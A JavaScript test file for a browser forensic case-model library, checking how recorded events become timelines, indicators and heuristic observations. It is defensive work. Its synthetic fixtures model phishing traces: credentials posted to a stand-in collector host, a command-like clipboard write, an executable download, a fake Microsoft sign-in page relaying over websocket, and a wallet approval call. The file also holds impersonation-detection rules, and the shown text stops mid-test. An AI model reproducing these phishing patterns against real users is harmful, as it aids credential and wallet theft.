'use strict';
const assert = require('node:assert');
const model = require('../lib/case-model');

assert.equal(model.categorize('click'), 'interaction');
assert.equal(model.categorize('keydown'), 'interaction');
assert.equal(model.categorize('did-navigate'), 'navigation');
assert.equal(model.categorize('page-navigation'), 'navigation');
assert.equal(model.categorize('network-request'), 'network');
assert.equal(model.categorize('response-body-unavailable'), 'network');
assert.equal(model.categorize('response-body-captured'), 'artifact');
assert.equal(model.categorize('websocket-frame-sent'), 'transport');
assert.equal(model.categorize('protocol-message'), 'transport');
assert.equal(model.categorize('console'), 'console');
assert.equal(model.categorize('javascript-dialog'), 'console');
assert.equal(model.categorize('permission-request'), 'security');
assert.equal(model.categorize('clipboard-write-attempt'), 'security');
assert.equal(model.categorize('paste'), 'security');
assert.equal(model.categorize('download-start'), 'download');
assert.equal(model.categorize('file-chooser-opened'), 'download');
assert.equal(model.categorize('screenshot'), 'artifact');
assert.equal(model.categorize('dom-snapshot'), 'artifact');
assert.equal(model.categorize('popup-request'), 'popup');
assert.equal(model.categorize('tab-created'), 'popup');
assert.equal(model.categorize('context-menu-opened'), 'popup');
assert.equal(model.categorize('video-track-start'), 'capture');
assert.equal(model.categorize('session-start'), 'capture');
assert.equal(model.categorize('health-status'), 'capture');
assert.equal(model.categorize('something-new'), 'capture');

assert.equal(model.pickBucketMs(1000, 240), 100);
assert.equal(model.pickBucketMs(10 * 60 * 1000, 240), 5000);
assert.equal(model.pickBucketMs(0, 240), 100);

const base = Date.parse('2026-01-01T00:00:00.000Z');
const at = (ms) => new Date(base + ms).toISOString();
const events = [
  { event_id: 'E1', type: 'session-start', timestamp_utc: at(0) },
  { event_id: 'E2', type: 'tab-created', timestamp_utc: at(10), tab_id: 'TAB-a', window_id: 'WIN-main', url: 'https://a.invalid/' },
  { event_id: 'E3', type: 'did-navigate', timestamp_utc: at(50), tab_id: 'TAB-a', window_id: 'WIN-main', url: 'https://a.invalid/landing' },
  { event_id: 'E4', type: 'page-title', timestamp_utc: at(60), tab_id: 'TAB-a', title: 'Landing' },
  { event_id: 'E5', type: 'network-request', timestamp_utc: at(70), tab_id: 'TAB-a', request_id: 'R1', url: 'https://a.invalid/landing', method: 'GET', resource_type: 'Document', upload_body_status: 'no-request-body-observed' },
  { event_id: 'E6', type: 'network-request', timestamp_utc: at(80), tab_id: 'TAB-a', request_id: 'R1', url: 'https://a.invalid/final', method: 'GET', redirect_response: { status: 302 } },
  { event_id: 'E7', type: 'network-response', timestamp_utc: at(90), tab_id: 'TAB-a', request_id: 'R1', url: 'https://a.invalid/final', status: 200, mime_type: 'text/html', remote_ip: '10.0.0.1', address_space: 'local' },
  { event_id: 'E8', type: 'response-body-captured', timestamp_utc: at(95), tab_id: 'TAB-a', request_id: 'R1', artifact_id: 'A1', sha256: 'abc', byte_length: 12 },
  { event_id: 'E9', type: 'click', timestamp_utc: at(1000), tab_id: 'TAB-a', window_id: 'WIN-main', action_id: 'ACT-1', target: { selector: 'a#popup' } },
  { event_id: 'E10', type: 'popup-request', timestamp_utc: at(1020), tab_id: 'TAB-a', popup_id: 'POP-1', opener_tab_id: 'TAB-a', popup_url: 'https://a.invalid/popup', disposition: 'foreground-tab', relation_confidence: 'derived', trigger_action_id: 'ACT-1' },
  { event_id: 'E11', type: 'tab-created', timestamp_utc: at(1030), tab_id: 'TAB-b', window_id: 'WIN-main', popup_id: 'POP-1', opener_tab_id: 'TAB-a', url: 'https://a.invalid/popup', disposition: 'foreground-tab' },
  { event_id: 'E12', type: 'network-request', timestamp_utc: at(1040), tab_id: 'TAB-b', request_id: 'R1', url: 'https://a.invalid/popup', method: 'GET' },
  { event_id: 'E13', type: 'screenshot', timestamp_utc: at(1100), tab_id: 'TAB-b', artifact_id: 'A2', sha256: 'def', reason: 'load' },
  { event_id: 'E14', type: 'download-start', timestamp_utc: at(2000), tab_id: 'TAB-b', download_id: 'D1', url: 'https://a.invalid/file.txt', filename: 'file.txt', total_bytes: 10 },
  { event_id: 'E15', type: 'download-complete', timestamp_utc: at(2100), tab_id: 'TAB-b', download_id: 'D1', state: 'completed', artifact_id: 'A3', sha256: 'ghi' },
  { event_id: 'E16', type: 'websocket-frame-received', timestamp_utc: at(2200), tab_id: 'TAB-a', request_id: 'WS1', payload: 'x' },
  { event_id: 'E17', type: 'context-menu-opened', timestamp_utc: at(3000), tab_id: 'TAB-a', menu_id: 'MENU-1', context_kind: 'link' },
  { event_id: 'E18', type: 'context-menu-command', timestamp_utc: at(3050), tab_id: 'TAB-a', menu_id: 'MENU-1', command_id: 'open-link-new-tab', outcome: 'ok', action_id: 'ACT-2' },
  { event_id: 'E19', type: 'tab-close', timestamp_utc: at(4000), tab_id: 'TAB-b' },
  { event_id: 'E20', type: 'session-finish', timestamp_utc: at(5000) }
];
events.push({ event_id: 'E21', type: 'popup-window-created', timestamp_utc: at(4500), tab_id: 'TAB-a', window_id: 'WIN-popup', popup_id: 'POP-9', opener_tab_id: 'TAB-a' });
const artifacts = [{ artifact_id: 'A1', kind: 'response-body', path: 'artifacts/abc.body' }, { artifact_id: 'A2', kind: 'screenshot', path: 'artifacts/def.png' }, { artifact_id: 'A3', kind: 'download', path: 'artifacts/ghi' }];
const built = model.buildCaseModel({ manifest: { case_id: 'CASE-T', created_utc: at(0), finished_utc: at(5000) }, events, artifacts });

assert.equal(built.duration_ms, 5000);
assert.equal(Object.keys(built.tabs).length, 2);
assert.equal(built.tabs['TAB-a'].title, 'Landing');
assert.equal(built.tabs['TAB-a'].url, 'https://a.invalid/landing');
assert.equal(built.tabs['TAB-b'].opener_tab_id, 'TAB-a');
assert.equal(built.tabs['TAB-b'].popup_id, 'POP-1');
assert.equal(built.tabs['TAB-b'].closed_utc, at(4000));
assert.deepEqual(built.windows['WIN-main'].tab_ids.sort(), ['TAB-a', 'TAB-b']);
assert.deepEqual(built.windows['WIN-popup'].tab_ids, [], 'an opener tab referenced by a popup-window event must not be listed under the popup window');
assert.equal(built.popups['POP-1'].destination_tab_id, 'TAB-b');
assert.equal(built.popups['POP-1'].relation_confidence, 'derived');
assert.equal(built.popups['POP-1'].trigger_action_id, 'ACT-1');
assert.equal(built.popups['POP-1'].status, 'bound');

// Same request id in two tabs stays separate.
const keys = Object.keys(built.requests);
assert.equal(keys.length, 2);
const reqA = built.requests['TAB-a||R1'];
assert.equal(reqA.redirects, 1);
assert.equal(reqA.url, 'https://a.invalid/final');
assert.equal(reqA.status, 200);
assert.equal(reqA.body_status, 'captured');
assert.equal(reqA.body_artifact_id, 'A1');
assert.equal(built.requests['TAB-b||R1'].body_status, null);
assert.equal(built.requests['TAB-b||R1'].url, 'https://a.invalid/popup');

assert.equal(built.downloads.D1.state, 'completed');
assert.equal(built.downloads.D1.artifact_id, 'A3');
assert.equal(built.actions['ACT-1'].effects.length, 1, 'popup request is an effect of the click');
assert.equal(built.actions['ACT-1'].effects[0], 9);
assert.equal(built.menus['MENU-1'].command_id, 'open-link-new-tab');
assert.equal(built.visuals.length, 1);
assert.equal(built.visuals[0].path, 'artifacts/def.png');
assert.equal(built.category_counts.network, 4);
assert.equal(built.category_counts.artifact, 2);
assert.equal(built.type_counts['network-request'], 3);

// Timeline buckets.
assert.equal(built.timeline.bucket_ms, 100, '5 s over 240 buckets picks 100 ms');
assert.equal(built.timeline.buckets.length, 51);
assert.equal(built.timeline.buckets[0].total, 8);
assert.equal(built.timeline.buckets[0].counts.network, 3);
assert.equal(built.timeline.buckets[0].counts.artifact, 1);
assert.equal(built.timeline.buckets[10].counts.interaction, 1);
assert.equal(built.timeline.buckets[10].counts.popup, 2);
assert.deepEqual(built.timeline.buckets[10].event_indexes, [8, 9, 10, 11]);
assert.equal(built.timeline.max_total, 8);
const custom = model.bucketEvents(events, { bucketMs: 1000 });
assert.equal(custom.buckets.length, 6);
assert.equal(custom.buckets[5].total, 1);
assert.equal(model.bucketEvents([], {}).buckets.length, 0);

// Relations.
const popupRelations = model.relatedEvents(built, events[9]);
const kinds = popupRelations.map((g) => g.kind);
assert.ok(kinds.includes('triggering-action'));
assert.ok(kinds.includes('popup'));
assert.equal(popupRelations.find((g) => g.kind === 'triggering-action').confidence, 'derived');
assert.deepEqual(popupRelations.find((g) => g.kind === 'triggering-action').event_indexes, [8]);
assert.deepEqual(popupRelations.find((g) => g.kind === 'popup').event_indexes, [10]);
const requestRelations = model.relatedEvents(built, events[4]);
assert.deepEqual(requestRelations[0].event_indexes, [5, 6, 7]);
assert.equal(model.relatedEvents(built, events[15]).length, 0, 'lone websocket frame has no relations');
assert.deepEqual(model.followingEvents(built, events, events[8], 100, 10), [9]);
assert.deepEqual(model.followingEvents(built, events, events[8], 5000, 10), [9, 15, 16, 17, 20]);
assert.equal(model.nearestVisual(built, base + 1500, 'TAB-b').delta_ms, -400);
assert.equal(model.nearestVisual(built, base + 1500, 'TAB-a'), null);

// Frame index seeking (compact rows).
const frameIndex = { frames: [[0, 0, base + 100], [1, 100, base + 200], [2, 200, base + 300]] };
assert.equal(model.nearestIndexedFrame(frameIndex, base + 150).frame_index, 0, 'ties resolve earlier');
assert.equal(model.nearestIndexedFrame(frameIndex, base + 151).frame_index, 1);
assert.equal(model.nearestIndexedFrame(frameIndex, base + 999).range, 'after-last-frame');
assert.equal(model.nearestIndexedFrame(frameIndex, base).delta_ms, 100);
assert.equal(model.nearestIndexedFrame({ frames: [] }, base), null);

// Indicators are derived from the model.
const ind = model.extractIndicators(built, events);
assert.equal(ind.hosts.length, 1);
assert.equal(ind.hosts[0].host, 'a.invalid');
assert.equal(ind.hosts[0].requests, 3);
assert.deepEqual(ind.hosts[0].ips, ['10.0.0.1']);
assert.deepEqual(ind.hosts[0].address_spaces, ['local']);
assert.equal(ind.ips[0].ip, '10.0.0.1');
assert.equal(ind.urls.length, 1);
assert.equal(ind.files.length, 1);
assert.equal(ind.files[0].sha256, 'ghi');
assert.equal(ind.redirects.length, 1);
assert.equal(ind.redirects[0].status, 302);
assert.equal(ind.popups.length, 1);
assert.equal(ind.popups[0].relation_confidence, 'derived');
assert.equal(ind.summary.public_hosts, 0);
assert.equal(ind.summary.files, 1);

// Observations are heuristic, cite events and never invent severity beyond weight labels.
events.push({ event_id: 'E22', type: 'input', timestamp_utc: at(900), tab_id: 'TAB-a', window_id: 'WIN-main', page_url: 'http://a.invalid/login', field: { name: 'password', type: 'password', sensitive: true, value_length: 9, value_hash: 'h' } });
events.push({ event_id: 'E23', type: 'network-request', timestamp_utc: at(950), tab_id: 'TAB-a', request_id: 'R9', url: 'https://collector.invalid/auth', method: 'POST' });
events.push({ event_id: 'E24', type: 'clipboard-write-attempt', timestamp_utc: at(960), tab_id: 'TAB-a', operation: 'write', phase: 'attempt', classification: 'powershell-like', content_length: 60, content_hash: 'abc', plaintext_retained: false });
events.push({ event_id: 'E25', type: 'download-complete', timestamp_utc: at(970), tab_id: 'TAB-a', download_id: 'D2', state: 'completed', filename: 'invoice.exe', artifact_id: 'A9', sha256: 'zzz', size: 10 });
const built2 = model.buildCaseModel({ manifest: { case_id: 'CASE-T' }, events, artifacts });
const obs = model.deriveObservations(built2, events);
const ids = obs.map((o) => o.id);
assert.ok(ids.includes('clipboard-command-like'));
assert.ok(ids.includes('credential-input'));
assert.ok(ids.includes('credential-input-over-http'));
assert.ok(ids.includes('executable-like-download'));
assert.ok(ids.includes('file-download'));
assert.equal(obs[0].weight, 'high', 'high-weight observations sort first');
const cred = obs.find((o) => o.id === 'credential-input');
assert.match(cred.title, /followed by 1 POST request\(s\) \(collector.invalid\)/, cred.title);
assert.equal(cred.weight, 'notable', 'a POST without a body is not treated as the credential submission');
assert.deepEqual(cred.event_indexes, [events.length - 4, events.length - 3]);
assert.ok(obs.every((o) => Array.isArray(o.event_indexes)));
assert.ok(!ids.includes('cross-origin-redirect'), 'same-host redirect is not flagged');

// Header interpretation.
const hi = model.interpretHeaders({ Server: 'nginx/1.25', Date: 'Wed, 05 Nov 2026 00:00:00 GMT', 'Last-Modified': 'Mon, 03 Nov 2026 00:00:00 GMT', 'Content-Type': 'text/html; charset=utf-8', 'Set-Cookie': 'ESTSAUTH=abc; Path=/; Secure; HttpOnly; SameSite=None', 'CF-Ray': '123', 'Cache-Control': 'no-store' }, { Referer: 'https://a.invalid/', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'navigate', 'Sec-Fetch-Dest': 'document' }, { url: 'https://a.invalid/x' });
assert.equal(hi.server, 'nginx/1.25'); assert.equal(hi.cdn, 'Cloudflare'); assert.equal(hi.cookies.length, 1); assert.equal(hi.cookies[0].name, 'ESTSAUTH'); assert.equal(hi.cookies[0].secure, true); assert.equal(hi.cookies[0].same_site, 'none'); assert.equal(hi.cookies[0].session, true);
assert.ok(hi.missing_security_headers.includes('Content-Security-Policy')); assert.ok(hi.missing_security_headers.includes('Strict-Transport-Security'));
assert.ok(hi.items.find((i) => i.label === 'Last modified').note.includes('2 days'));
assert.ok(hi.items.find((i) => i.label === 'Fetch metadata').value.includes('site=same-origin'));
assert.equal(model.interpretHeaders({ 'content-type': 'image/png' }, {}, {}).missing_security_headers.length, 0, 'non-HTML responses are not judged on page security headers');

// AitM / brand cues and JSON-RPC derivations.
const aitm = [
  { event_id: 'M1', type: 'tab-created', timestamp_utc: at(0), tab_id: 'TAB-m', window_id: 'WIN-main', url: 'https://login-corp-sso.invalid/common/oauth2' },
  { event_id: 'M2', type: 'did-navigate', timestamp_utc: at(10), tab_id: 'TAB-m', url: 'https://login-corp-sso.invalid/common/oauth2' },
  { event_id: 'M3', type: 'page-title', timestamp_utc: at(20), tab_id: 'TAB-m', title: 'Sign in to your account' },
  { event_id: 'M4', type: 'network-response', timestamp_utc: at(25), tab_id: 'TAB-m', request_id: 'Q1', url: 'https://login-corp-sso.invalid/common/oauth2', status: 200, mime_type: 'text/html', response_headers: { server: 'nginx' }, security_details: { issuer: "Let's Encrypt", subject_name: 'login-corp-sso.invalid', protocol: 'TLS 1.3', valid_from: 1760000000 } },
  { event_id: 'M5', type: 'network-request', timestamp_utc: at(30), tab_id: 'TAB-m', request_id: 'Q2', url: 'https://aadcdn.msftauth.net/shared/1.0/content/js/ConvergedLogin.js', method: 'GET', resource_type: 'Script' },
  { event_id: 'M6', type: 'websocket-open', timestamp_utc: at(40), tab_id: 'TAB-m', request_id: 'W1', url: 'wss://login-corp-sso.invalid/relay' },
  { event_id: 'M7', type: 'input', timestamp_utc: at(50), tab_id: 'TAB-m', page_url: 'https://login-corp-sso.invalid/common/oauth2', field: { name: 'passwd', type: 'password', sensitive: true, value_length: 10 } },
  { event_id: 'M8', type: 'network-request', timestamp_utc: at(60), tab_id: 'TAB-m', request_id: 'Q3', url: 'https://rpc-node.invalid/', method: 'POST', post_data: '{"jsonrpc":"2.0","id":1,"method":"eth_sendTransaction","params":[{"from":"0x1","to":"0x2","value":"0x5","data":"0x095ea7b3"}]}' },
  { event_id: 'M9', type: 'websocket-frame-received', timestamp_utc: at(70), tab_id: 'TAB-m', request_id: 'W1', payload: '{"jsonrpc":"2.0","id":1,"result":"0xdeadbeef"}' },
  { event_id: 'M10', type: 'tab-created', timestamp_utc: at(80), tab_id: 'TAB-real', window_id: 'WIN-main', url: 'https://login.microsoftonline.com/common/oauth2' },
  { event_id: 'M11', type: 'page-title', timestamp_utc: at(90), tab_id: 'TAB-real', title: 'Sign in to your account' }
];
const aitmModel = model.buildCaseModel({ manifest: { case_id: 'CASE-M' }, events: aitm, artifacts: [] });
const aitmInd = model.extractIndicators(aitmModel, aitm);
assert.equal(aitmInd.rpc.length, 2); assert.equal(aitmInd.rpc[0].method, 'eth_sendTransaction'); assert.equal(aitmInd.rpc[0].sensitive, true); assert.equal(aitmInd.rpc[0].transport, 'http'); assert.equal(aitmInd.rpc[1].transport, 'websocket'); assert.equal(aitmInd.rpc[1].kind, 'result');
assert.equal(aitmInd.summary.rpc_sensitive, 1);
const hostRow = aitmInd.hosts.find((h) => h.host === 'login-corp-sso.invalid'); assert.deepEqual(hostRow.servers, ['nginx']); assert.equal(hostRow.tls.issuer, "Let's Encrypt"); assert.equal(hostRow.brand, null);
assert.equal(aitmInd.hosts.find((h) => h.host === 'aadcdn.msftauth.net').brand_asset, 'microsoft');
const aitmObs = model.deriveObservations(aitmModel, aitm, aitmInd); const aitmIds = aitmObs.map((o) => o.id);
for (const id of ['brand-impersonation-host', 'brand-assets-on-foreign-document', 'tls-certificate-on-impersonating-host', 'websocket-on-impersonating-page', 'credentials-entered-on-impersonating-host', 'wallet-rpc-sensitive', 'blockchain-rpc-endpoint']) assert.ok(aitmIds.includes(id), `expected observation ${id}`);
assert.ok(aitmObs.filter((o) => o.id === 'brand-impersonation-host').every((o) => o.tab_id === 'TAB-m'), 'the genuine microsoftonline.com tab must not be flagged');
assert.equal(aitmObs.find((o) => o.id === 'brand-impersonation-host').brand, 'microsoft');
assert.ok(model.brandForHost('login.microsoftonline.com')); assert.equal(model.brandForHost('login-corp-sso.invalid'), null); assert.ok(model.brandAssetFor('ssl.gstatic.com', '/accounts/static/x.js')); assert.equal(model.brandAssetFor('fonts.gstatic.com', '/s/roboto'), null);

// False-positive guards from the viewer review.
function obsFor(list) { const m = model.buildCaseModel({ manifest: { case_id: 'X' }, events: list, artifacts: [] }); return model.deriveObservations(m, list, model.extractIndicators(m, list)).map((o) => o.id); }
const reuters = [{ event_id: 'R1', type: 'tab-created', timestamp_utc: at(0), tab_id: 'T', window_id: 'W', url: 'https://www.reuters.com/markets/outlook-2026' }, { event_id: 'R2', type: 'did-navigate', timestamp_utc: at(1), tab_id: 'T', url: 'https://www.reuters.com/markets/outlook-2026' }, { event_id: 'R3', type: 'page-title', timestamp_utc: at(2), tab_id: 'T', title: 'Economic outlook 2026 | Reuters' }];
assert.ok(!obsFor(reuters).includes('brand-impersonation-host'), 'a news page mentioning "outlook" is not Microsoft impersonation');
const fonts = [{ event_id: 'G1', type: 'tab-created', timestamp_utc: at(0), tab_id: 'T', window_id: 'W', url: 'https://blog.example.invalid/login' }, { event_id: 'G2', type: 'did-navigate', timestamp_utc: at(1), tab_id: 'T', url: 'https://blog.example.invalid/login' }, { event_id: 'G3', type: 'network-request', timestamp_utc: at(2), tab_id: 'T', request_id: 'F', url: 'https://fonts.gstatic.com/s/roboto/v30/x.woff2', method: 'GET', resource_type: 'Font' }];
assert.ok(!obsFor(fonts).includes('brand-assets-on-foreign-document'), 'Google Fonts are not sign-in assets');
// A "Sign in with Apple" button is Apple's published script for other sites (appleid.auth.js under /appleauth/static/jsapi/). The four real
// sign-in pages that earned "brand sign-in on another host" (reddit.com twice, wordpress.com, strava.com) loaded only that, and two were rated high.
// The files of Apple's own sign-in page (under /appleauth/static/bin/) on another site's sign-in page are still reported.
{ const page = (id, asset) => [{ event_id: id + '1', type: 'tab-created', timestamp_utc: at(0), tab_id: 'T', window_id: 'W', url: 'https://www.shop.example/login' }, { event_id: id + '2', type: 'did-navigate', timestamp_utc: at(1), tab_id: 'T', url: 'https://www.shop.example/login' }, { event_id: id + '3', type: 'network-request', timestamp_utc: at(2), tab_id: 'T', request_id: id, url: asset, method: 'GET', resource_type: /css$/.test(asset) ? 'Stylesheet' : 'Script' }];
  assert.ok(!obsFor(page('A', 'https://appleid.cdn-apple.com/appleauth/static/jsapi/appleid/1/en_US/appleid.auth.js')).includes('brand-assets-on-foreign-document'), 'the Sign in with Apple button script is not a copy of Apple\u2019s sign-in page');
  assert.equal(model.brandAssetFor('appleid.cdn-apple.com', '/appleauth/static/jsapi/appleid/1/en_GB/appleid.auth.js'), null);
  assert.ok(obsFor(page('B', 'https://appleid.cdn-apple.com/appleauth/static/bin/cb1234567890/dist/widget.css')).includes('brand-assets-on-foreign-document'), 'the files of Apple\u2019s own sign-in page are still reported');
  assert.ok(model.brandAssetFor('idmsa.apple.com', '/appleauth/auth/signin')); }
const genuine = [{ event_id: 'M1', type: 'tab-created', timestamp_utc: at(0), tab_id: 'T', window_id: 'W', url: 'https://www.microsoft365.com/login' }, { event_id: 'M2', type: 'did-navigate', timestamp_utc: at(1), tab_id: 'T', url: 'https://www.microsoft365.com/login' }, { event_id: 'M3', type: 'page-title', timestamp_utc: at(2), tab_id: 'T', title: 'Sign in to your account' }, { event_id: 'M4', type: 'input', timestamp_utc: at(3), tab_id: 'T', page_url: 'https://www.microsoft365.com/login', field: { name: 'passwd', type: 'password', sensitive: true, value_length: 9 } }];
assert.ok(!obsFor(genuine).includes('brand-impersonation-host'), 'genuine microsoft365.com is not flagged');
const s3 = [{ event_id: 'S1', type: 'tab-created', timestamp_utc: at(0), tab_id: 'T', window_id: 'W', url: 'https://acct-verify.s3.amazonaws.com/index.html' }, { event_id: 'S2', type: 'did-navigate', timestamp_utc: at(1), tab_id: 'T', url: 'https://acct-verify.s3.amazonaws.com/index.html' }, { event_id: 'S3', type: 'page-title', timestamp_utc: at(2), tab_id: 'T', title: 'Sign in to your account' }, { event_id: 'S4', type: 'input', timestamp_utc: at(3), tab_id: 'T', page_url: 'https://acct-verify.s3.amazonaws.com/index.html', field: { name: 'passwd', type: 'password', sensitive: true, value_length: 9 } }];
const s3obs = obsFor(s3); assert.ok(s3obs.includes('brand-impersonation-host'), `Microsoft page on S3 hosting must be flagged: ${s3obs}`); assert.ok(s3obs.includes('credentials-entered-on-impersonating-host'));
assert.equal(model.brandForHost('acct-verify.s3.amazonaws.com'), null); assert.equal(model.brandHostingFor('x.blob.core.windows.net').id, 'microsoft'); assert.ok(model.brandForHost('m365.cloud.microsoft')); assert.ok(model.brandForHost('blog.google'));
const bank = [{ event_id: 'B1', type: 'network-request', timestamp_utc: at(0), tab_id: 'T', request_id: 'Q', url: 'https://api.bank.invalid/rpc', method: 'POST', post_data: '{"id":7,"method":"sendTransaction","params":{"to":"IBAN"}}' }, { event_id: 'B2', type: 'network-request', timestamp_utc: at(1), tab_id: 'T', request_id: 'Q2', url: 'https://api.bank.invalid/rpc', method: 'POST', post_data: '{"id":8,"method":"login","params":{}}' }];
const bankModel = model.buildCaseModel({ manifest: { case_id: 'B' }, events: bank, artifacts: [] }); const bankInd = model.extractIndicators(bankModel, bank);
assert.equal(bankInd.rpc.length, 0, 'unversioned non-chain methods are not JSON-RPC calls'); assert.ok(!obsFor(bank).includes('wallet-rpc-sensitive'));
const { decodeJsonRpc: dj } = require('../lib/protocol-decoders/jsonrpc');
assert.equal(dj('{"jsonrpc":"2.0","id":1,"method":"sendTransaction","params":[]}').messages[0].sensitive_method, true, 'versioned Solana-style signing stays sensitive');
assert.equal(dj('{"id":1,"method":"eth_sendTransaction","params":[]}').messages[0].sensitive_method, true, 'unversioned but chain-prefixed is still RPC');
assert.equal(dj('{"id":1,"method":"SendTransaction","params":[]}').messages.length, 0, 'method matching is case-sensitive');
// Journaled protocol-message events are consumed first and truncated bodies are not re-decoded.
const journaled = [{ event_id: 'J1', type: 'network-request', timestamp_utc: at(0), tab_id: 'T', request_id: 'Q', url: 'https://rpc.invalid/', method: 'POST', post_data: '{"jsonrpc":"2.0","id":1,"method":"eth_sendTransaction","params":[{"data":"0x' + 'ab'.repeat(900) + '"}]}'.slice(0, 1200) + ' … [2000 bytes; full value is in events.ndjson.gz]' }, { event_id: 'J2', type: 'protocol-message', timestamp_utc: at(0), tab_id: 'T', request_id: 'Q', transport: 'http', direction: 'request', url: 'https://rpc.invalid/', protocol: 'json-rpc', method: 'eth_sendTransaction', message_kind: 'request', chain_family: 'ethereum-json-rpc', sensitive_method: true, source_id: 'decoder.jsonrpc' }];
const jm = model.buildCaseModel({ manifest: { case_id: 'J' }, events: journaled, artifacts: [] }); const jind = model.extractIndicators(jm, journaled);
assert.equal(jind.rpc.length, 1); assert.equal(jind.rpc[0].journaled, true); assert.equal(jind.rpc[0].sensitive, true);
assert.ok(model.interpretHeaders({ date: 'Wed, 05 Nov 2026 00:00:00 GMT', 'last-modified': 'Thu, 06 Nov 2026 00:00:00 GMT' }, {}, {}).items.find((i) => i.label === 'Last modified').note.includes('clock skew'));
const ipObs = (() => { const l = [{ event_id: 'I1', type: 'tab-created', timestamp_utc: at(0), tab_id: 'T', window_id: 'W', url: 'http://203.0.113.9/x' }, { event_id: 'I2', type: 'did-navigate', timestamp_utc: at(1), tab_id: 'T', url: 'http://203.0.113.9/x' }]; const m = model.buildCaseModel({ manifest: {}, events: l, artifacts: [] }); return model.deriveObservations(m, l).find((o) => o.id === 'navigation-to-ip-literal'); })();
assert.deepEqual(ipObs.event_indexes, [1], 'ip-literal observation cites the navigation event');

// Granted permissions become observations with who decided.
const grants = [{ event_id: 'P1', type: 'permission-prompt', timestamp_utc: at(0), tab_id: 'T', origin: 'https://x.invalid', permission: 'geolocation', prompt_id: 'PERM-1' }, { event_id: 'P2', type: 'permission-request', timestamp_utc: at(3000), tab_id: 'T', origin: 'https://x.invalid', permission: 'geolocation', decision: 'allowed-for-origin', decided_by: 'analyst', prompt_id: 'PERM-1', decision_latency_ms: 2900 }, { event_id: 'P3', type: 'permission-request', timestamp_utc: at(4000), tab_id: 'T', origin: 'https://x.invalid', permission: 'notifications', decision: 'denied-by-default', decided_by: 'case-policy' }];
const gm = model.buildCaseModel({ manifest: {}, events: grants, artifacts: [] }); const gind = model.extractIndicators(gm, grants); const gobs = model.deriveObservations(gm, grants, gind);
const geo = gind.permissions.find((p) => p.permission === 'geolocation'); assert.equal(geo.granted, true); assert.equal(geo.decided_by, 'analyst'); assert.equal(geo.grant_event_index, 1);
const granted = gobs.find((o) => o.id === 'permission-granted'); assert.ok(granted); assert.equal(granted.weight, 'notable'); assert.match(granted.detail, /Allowed by the analyst/); assert.deepEqual(granted.event_indexes, [1]);
assert.ok(gobs.find((o) => o.id === 'permission-request' && /notifications/.test(o.title)));

// Works without Node globals (simulates browser inlining).
const vm = require('node:vm');
const source = require('node:fs').readFileSync(require.resolve('../lib/case-model.js'), 'utf8');
const sandbox = { self: {} };
vm.runInNewContext(require('node:fs').readFileSync(require.resolve('../lib/protocol-decoders/jsonrpc.js'), 'utf8'), sandbox);
vm.runInNewContext(source, sandbox);
assert.equal(typeof sandbox.self.FWRJsonRpc.decodeJsonRpc, 'function');
assert.equal(typeof sandbox.self.FWRCaseModel.buildCaseModel, 'function');
assert.equal(sandbox.self.FWRCaseModel.categorize('click'), 'interaction');

console.log(JSON.stringify({ ok: true, test: 'case-model' }));

// Capability usage: a microphone capture window linked to its grant, with sinks and release.
{
  const t0 = Date.parse(at(0));
  const ev = [
    { event_id: 'U1', type: 'session-start', timestamp_utc: at(0) },
    { event_id: 'U2', type: 'permission-request', timestamp_utc: at(100), tab_id: 'TAB-u', origin: 'http://evil.test', permission: 'media', decision: 'allowed-once', decided_by: 'analyst', simulated: { kind: 'media', devices: 'synthetic-test-devices' } },
    { event_id: 'U3', type: 'main-world-hook-event', timestamp_utc: at(200), tab_id: 'TAB-u', origin: 'http://evil.test', page_url: 'http://evil.test/x', hook_event_name: 'media-capture-started', hook_data: { capture_id: 'CAP-1', source: 'getUserMedia', kinds: ['audio'], tracks: [{ kind: 'audio' }] } },
    { event_id: 'U4', type: 'main-world-hook-event', timestamp_utc: at(300), tab_id: 'TAB-u', origin: 'http://evil.test', hook_event_name: 'media-stream-sink', hook_data: { capture_id: 'CAP-1', sink: 'webrtc' } },
    { event_id: 'U5', type: 'main-world-hook-event', timestamp_utc: at(5200), tab_id: 'TAB-u', origin: 'http://evil.test', hook_event_name: 'media-capture-heartbeat', hook_data: { capture_id: 'CAP-1', kinds: ['audio'], live_tracks: 1, elapsed_ms: 5000, sinks: ['webrtc'] } },
    { event_id: 'U6', type: 'main-world-hook-event', timestamp_utc: at(7200), tab_id: 'TAB-u', origin: 'http://evil.test', hook_event_name: 'media-capture-ended', hook_data: { capture_id: 'CAP-1', duration_ms: 7000, end_reason: 'stopped-by-page', sinks: ['webrtc'], recorder_bytes: 0 } },
    { event_id: 'U7', type: 'main-world-hook-event', timestamp_utc: at(400), tab_id: 'TAB-u', origin: 'http://evil.test', hook_event_name: 'media-capture-started', hook_data: { capture_id: 'CAP-2', source: 'getUserMedia', kinds: ['video'], tracks: [{ kind: 'video' }] } },
    { event_id: 'U8', type: 'main-world-hook-event', timestamp_utc: at(9400), tab_id: 'TAB-u', origin: 'http://evil.test', hook_event_name: 'media-capture-heartbeat', hook_data: { capture_id: 'CAP-2', kinds: ['video'], live_tracks: 1, elapsed_ms: 9000, sinks: [] } },
    { event_id: 'U9', type: 'main-world-hook-event', timestamp_utc: at(500), tab_id: 'TAB-u', origin: 'http://other.test', page_url: 'http://other.test/', hook_event_name: 'media-capture-started', hook_data: { capture_id: 'CAP-3', source: 'getUserMedia', kinds: ['audio'], tracks: [] } },
    { event_id: 'U10', type: 'main-world-hook-event', timestamp_utc: at(600), tab_id: 'TAB-u', origin: 'http://evil.test', hook_event_name: 'geolocation-watch-started', hook_data: { call_id: 'GEO-1', watch_id: 1 } },
    { event_id: 'U11', type: 'main-world-hook-event', timestamp_utc: at(700), tab_id: 'TAB-u', origin: 'http://evil.test', hook_event_name: 'geolocation-result', outcome: 'success', hook_data: { call_id: 'GEO-1', method: 'watchPosition', outcome: 'success', position: { latitude: 51.5, longitude: -0.1, accuracy: 50 } } },
    { event_id: 'U12', type: 'main-world-hook-event', timestamp_utc: at(800), tab_id: 'TAB-u', origin: 'http://evil.test', hook_event_name: 'notification-shown', hook_data: { title_length: 5 } },
    { event_id: 'U13', type: 'session-end', timestamp_utc: at(10000) },
  ];
  const m = model.buildCaseModel({ manifest: { case_id: 'CASE-U' }, events: ev, artifacts: [] });
  const ind = model.extractIndicators(m, ev);
  const use = ind.capability_usage;
  assert.equal(use.length, 5, 'two captures + one unmatched capture + geolocation + notifications');
  const mic = use.find((u) => u.capture_id === 'CAP-1');
